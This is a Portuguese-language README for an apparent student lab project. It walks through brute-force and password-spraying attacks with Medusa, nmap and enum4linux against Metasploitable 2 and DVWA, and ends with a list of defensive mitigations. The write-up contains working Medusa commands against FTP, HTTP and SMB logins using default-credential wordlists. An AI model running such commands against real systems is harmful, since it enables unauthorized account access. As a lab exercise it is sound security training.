# Auditoria de Segurança com Kali Linux e Medusa

## Sobre

Projeto desenvolvido durante o desafio da Digital Innovation One (DIO), com o objetivo de compreender ataques de força bruta em ambientes controlados utilizando Kali Linux e a ferramenta Medusa.

Todo o conteúdo apresentado foi realizado exclusivamente em ambiente de laboratório.

---

# Objetivos

- Aprender o funcionamento do Medusa;
- Configurar um ambiente utilizando máquinas virtuais;
- Simular ataques de força bruta;
- Entender técnicas de Password Spraying;
- Conhecer medidas de mitigação.

---

# Ambiente utilizado

- Kali Linux
- Metasploitable 2
- DVWA
- VirtualBox
- Medusa
- Nmap

---

# Topologia

```
Kali Linux
      │
 Host-Only Network
      │
Metasploitable 2
```

---

# Descoberta de serviços

Antes dos testes foi realizado um scan utilizando o Nmap.

```bash
nmap -sV 192.168.56.101
```

Serviços encontrados:

- FTP
- HTTP
- SSH
- SMB

---

# Cenário 1 — FTP

Wordlist de usuários:

- msfadmin
- admin
- user

Wordlist de senhas:

- password
- 123456
- msfadmin

Comando utilizado:

```bash
medusa -h 192.168.56.101 -u msfadmin -P wordlists/senhas.txt -M ftp
```

Resultado esperado:

```
ACCOUNT FOUND
```

---

# Cenário 2 — DVWA

Foi realizado um estudo sobre ataques em formulários Web utilizando o DVWA.

Exemplo de comando:

```bash
medusa -h 192.168.56.101 -u admin -P wordlists/senhas.txt -M http
```

---

# Cenário 3 — SMB

Primeiramente foi feita a enumeração dos usuários.

```bash
enum4linux 192.168.56.101
```

Depois foi realizado Password Spraying.

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -p password -M smbnt
```

---

# Mitigações

- MFA
- Senhas fortes
- Bloqueio após tentativas
- Fail2Ban
- Monitoramento de logs
- Políticas de senha
- Segmentação da rede

---

# Aprendizados

Durante este projeto foi possível compreender:

- funcionamento do Medusa;
- diferenças entre força bruta e Password Spraying;
- importância da enumeração de usuários;
- principais mecanismos de defesa contra ataques de autenticação.

---

# Referências

- https://www.kali.org/
- https://nmap.org/
- http://www.dvwa.co.uk/
- http://www.foofus.net/jmk/medusa/medusa.html
